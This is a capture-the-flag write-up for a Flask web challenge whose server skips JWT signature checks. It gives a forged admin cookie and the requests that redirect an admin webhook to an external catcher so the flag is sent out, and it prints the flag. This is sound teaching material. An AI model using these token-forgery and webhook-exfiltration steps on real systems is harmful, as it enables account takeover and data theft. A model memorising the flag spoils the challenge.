# My Product

**themCTF 2026** | Web | 100 pts

"Harven" is a small Flask + SQLite enterprise portal — staff register, log in, submit inquiries,
and an admin reviews or escalates them. Sessions are tracked with a **JWT** (JSON Web Token): a
small, signed blob of claims like `{"username": "alice"}` that's only supposed to be trustworthy
because the server checks a cryptographic signature before believing what's inside it. The bug
here is blunt — the server reads the claims but never actually checks that signature.

## Overview

Here's the shape of the app — a handful of routes that only make sense once you see them
together:

```
staff/register, staff/login -> hv_session (JWT cookie, not HttpOnly)
staff_inbox                 -> submit/escalate inquiries (regular user)
admin_inbox                 -> review escalated inquiries (admin only)
admin/integrations          -> set a webhook URL (admin only)
admin/integrations/sync     -> POST {"flag": FLAG} to that webhook (admin only)
```

There is no endpoint that ever puts the flag directly in an HTTP response — the only place it
goes is out through that webhook call, so getting it means exfiltrating it out-of-band rather
than just reading a page.

## The Bug — signature verification disabled

`app.py` shows the whole problem in one line. Normally, `jwt.decode()` cryptographically verifies
that a token's signature matches its contents — that's the entire point of a JWT, proving nobody
tampered with the claims inside. Here, that check is explicitly turned off:

```python
def decode_token(token):
    # Legacy SSO compatibility mode.
    return jwt.decode(token, options={"verify_signature": False})
```

And admin status is decided purely by trusting one of those unverified claims:

```python
"is_admin": payload["username"] == "admin",
```

Since nothing checks the signature, anyone can hand-write their own JWT claiming
`{"username": "admin"}`, tack on any garbage as the signature, and the server will treat them as
the admin user. The registration form does block picking the username `admin` — but that's
irrelevant. The exploit never registers or logs in at all; it just mints the token directly.

## Exploit

With that bug in hand, the whole path is three requests and zero valid signatures:

1. **Forge the admin cookie.** Base64url-encode the header `{"alg":"HS256","typ":"JWT"}` and the
   payload `{"sub":"1","username":"admin"}`, join them with a dot, and tack on any garbage as the
   third (signature) segment — the server never looks at it:

   ```
   hv_session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhZG1pbiJ9.Zm9yZ2Vk
   ```

   `GET /admin/integrations` with this cookie returns 200. (Sending no cookie at all gives a 302
   redirect to the login page, which confirms the admin gate is real — it's just trivially
   bypassed.)

2. **Point the integration webhook at our own listener:**

   ```
   POST /admin/integrations
   Cookie: hv_session=<forged token>
   Body:   webhook_url=<our catcher URL>
   ```

3. **Trigger the sync**, which makes the server POST the flag straight to us:

   ```
   POST /admin/integrations/sync
   Cookie: hv_session=<forged token>
   ```

   ```python
   requests.post(get_webhook_url(app), json={"flag": os.environ.get("FLAG")})
   ```

We stood up a one-shot [webhook.site](https://webhook.site) catcher, pointed the app at it, and
fired the sync request against the live instance. It landed:

```json
{"event": "crm.sync", "token": "THEM?!CTF{e5b57528-7be6-4ae8-828b-631b9f922e32}"}
```

Full solver: `solve.sh`.

### Dead ends

- `/api/inquiry/<int>` is a public **IDOR** (Insecure Direct Object Reference — just change the
  ID in the URL to look at someone else's record), but it only leaks `{id, sector, status}` — no
  flag there.
- `/export/<path:inquiry_id>` accepts a Flask `<path:>` converter, which looked like a promising
  path-traversal angle, but it just returns a static "Export queued." string.
- A background thread quietly logs in as admin every 30 seconds. A red herring — it isn't needed,
  since the JWT bypass already gives us admin directly.

## Flag

```
THEM?!CTF{e5b57528-7be6-4ae8-828b-631b9f922e32}
```
